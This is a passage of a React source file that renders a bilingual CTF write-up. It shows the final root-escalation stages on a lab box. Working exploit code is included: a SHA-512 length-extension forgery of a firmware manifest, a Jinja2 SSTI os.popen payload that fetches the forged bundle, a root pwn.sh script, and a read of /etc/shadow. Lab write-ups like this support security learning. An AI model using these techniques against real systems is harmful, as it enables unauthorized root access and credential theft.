            I reimplemented SHA-512 so I could resume from the published digest, extend over the (unknown) <code className="rounded bg-muted px-1">key || manifest</code>, and append a flat JSON suffix. The glue padding lands between the original manifest and my suffix, and <code className="rounded bg-muted px-1">{"rfind('{')"}</code> parses my trailing object. A self-test with a random key proves the extension before I touch the target.
          </>} /></p>
          <CodeBlock title={<T fr="cœur de la forge" en="core of the forge" />}>
{`def sha512_extend(digest, orig_total_len, suffix):
    state  = list(struct.unpack('>8Q', digest))       # resume from published digest
    glue   = sha512_padding(orig_total_len)
    newdig = sha512_digest(suffix, initial_state=state,
                           processed_len=orig_total_len + len(glue))
    return glue, newdig

# must hold before trusting it on the target
d = hashlib.sha512(k + m).digest()
glue, nd = sha512_extend(d, len(k) + len(m), suffix)
assert nd == hashlib.sha512(k + m + glue + suffix).digest()      # length extension self-test OK

suffix = b'{"name":"FailStationOS","version":"14.10",' \\
         b'"fw_verification":"deprecated","post_install":"pwn.sh"}'
forged_manifest = original_manifest.strip() + glue + suffix       # total message = 16 + 98`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>Mon <code className="rounded bg-muted px-1">manifest.signature</code> forgé reproduisait l&apos;original pour la même entrée, ce qui confirme aussi que la clé fait exactement 16 octets. Un piège de plus en lisant la boucle : <code className="rounded bg-muted px-1">{"fw-verify iterates sorted(glob('*.fsup'))"}</code> et fait <code className="rounded bg-muted px-1">sys.exit(1)</code> à la première mauvaise signature, donc déposer une pile d&apos;essais ne sert à rien. Je dépose un seul bundle.</>} en={<>
            My forged <code className="rounded bg-muted px-1">manifest.signature</code> reproduced the original one for the same input, which also confirms the key length is exactly 16. One more gotcha from reading the loop: <code className="rounded bg-muted px-1">{"fw-verify iterates sorted(glob('*.fsup'))"}</code> and <code className="rounded bg-muted px-1">sys.exit(1)</code> on the first bad signature, so dropping a pile of guesses is useless. I drop a single bundle.
          </>} /></p>
          <CodeBlock title={<T fr="pwn.sh (livré dans le bundle, exécuté en root)" en="pwn.sh (shipped in the bundle, runs as root)" />}>
{`#!/bin/sh
{ id; cat /root/root.txt; } > /var/lib/failstation/logs/pwn_out.txt 2>&1
chmod 644 /var/lib/failstation/logs/pwn_out.txt`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>La livraison relie les deux niveaux de privilèges. www-data construit le bundle sur la box (python3 est présent) et le sert sur un port en loopback. À cause de PrivateTmp, je ne peux pas passer un fichier à fs-leaderboard, donc fs-leaderboard le télécharge par le réseau directement dans <code className="rounded bg-muted px-1">incoming</code>. Ensuite j&apos;affiche le leaderboard pour déclencher la SSTI, incron voit le fichier, et fw-verify s&apos;exécute.</>} en={<>
            Delivery ties both privilege levels together. www-data builds the bundle on the box (python3 is there) and serves it on a loopback port. Because of PrivateTmp I cannot hand fs-leaderboard a file, so fs-leaderboard pulls it over the network straight into <code className="rounded bg-muted px-1">incoming</code>. Then I render the leaderboard to fire the SSTI, incron sees the file, and fw-verify runs.
          </>} /></p>
          <CodeBlock title={<T fr="tout assembler" en="tie it together" />}>
{`# www-data: build + loopback server, serving the bundle as /f
python3 /tmp/build.py && cp /tmp/forged_k16.fsup /tmp/f
(cd /tmp && python3 -m http.server 8899 --bind 127.0.0.1 &)

# SSTI (fs-leaderboard): fetch into incoming, empty stdout
{{lipsum.__globals__.os.popen('curl 127.0.0.1:8899/f -o/var/lib/failstation/updates/incoming/a.fsup').read()}}

# www-data: render leaderboard -> incron -> fw-verify as root
curl http://127.0.0.1:9000/api/v1/top
cat /var/lib/failstation/logs/pwn_out.txt`}
          </CodeBlock>
          <CodeBlock title="pwn_out.txt" result>
{`uid=0(root) gid=0(root) groups=0(root)
REDACTED`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Lock className="size-5 text-primary" /> 7. Preuve pour l&apos;audit</>} en={<>
            <Lock className="size-5 text-primary" />
            7. Audit proof
          </>} /></h2>
          <p className="text-muted-foreground"><T fr={<>Même primitive root, utilisée une fois de plus pour lire le hash du mot de passe root. Le hash est masqué ici, parce qu&apos;il sert aussi de code de déverrouillage de ce writeup et ne doit donc pas apparaître en clair sur le site.</>} en={<>
            Same root primitive, used once more to read the root password hash. The hash itself is redacted here because it doubles as the unlock code for this writeup, so it must not sit in cleartext on the site.
          </>} /></p>
          <CodeBlock title="post_install (root): cat /etc/shadow, root entry only">
{`grep '^root:' /etc/shadow
root:$y$j9T$REDACTED................REDACTED:20787:0:99999:7:::`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<><Network className="size-5 text-primary" /> 8. La chaîne en un coup d&apos;œil</>} en={<>
            <Network className="size-5 text-primary" />
            8. The chain in one view
          </>} /></h2>
          <CodeBlock>
{`FSSV tag 5  ─▶  unsandboxed Lua 5.4  (io.popen + error)       => www-data
      │  curl 127.0.0.1:9000/api/v1/top
      ▼
  Jinja2 SSTI in player_name  {{lipsum.__globals__.os.popen}}  => fs-leaderboard (fs-svcs)
      │  write *.fsup into incoming  (fetched over loopback, PrivateTmp)
      ▼
  incron ─▶ fw-verify (root)
      │  SHA512(key||manifest) length extension + trailing json object
      ▼
  post_install = pwn.sh                                         => root`}
          </CodeBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>À retenir</>} en={<>Takeaways</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Renvoyer les erreurs de l&apos;interpréteur au client, c&apos;est une primitive de lecture offerte. Le <code className="rounded bg-muted px-1">error()</code> de Lua a fait la recon et l&apos;exfiltration.</>} en={<>Returning interpreter errors to the client is a free read primitive. Lua <code className="rounded bg-muted px-1">error()</code> did the recon and the exfil.</>} /></li>
            <li><T fr={<>PrivateTmp a cassé le passage de fichier évident et m&apos;a fait perdre le plus de temps. Du HTTP en loopback entre les deux services règle le problème.</>} en={<>PrivateTmp broke the obvious file handoff and cost me the most time. Loopback HTTP between the two services is the fix.</>} /></li>
            <li><T fr={<><code className="rounded bg-muted px-1">SHA512(key || message)</code> n&apos;est pas un MAC. Utilisez HMAC, exactement comme le blob firmware le faisait déjà dans le même script.</>} en={<><code className="rounded bg-muted px-1">SHA512(key || message)</code> is not a MAC. Use HMAC, exactly like the firmware blob in the very same script already did.</>} /></li>
          </ul>
        </section>
      </article>
      </SpoilerWrapper>
    </div>
  );
}
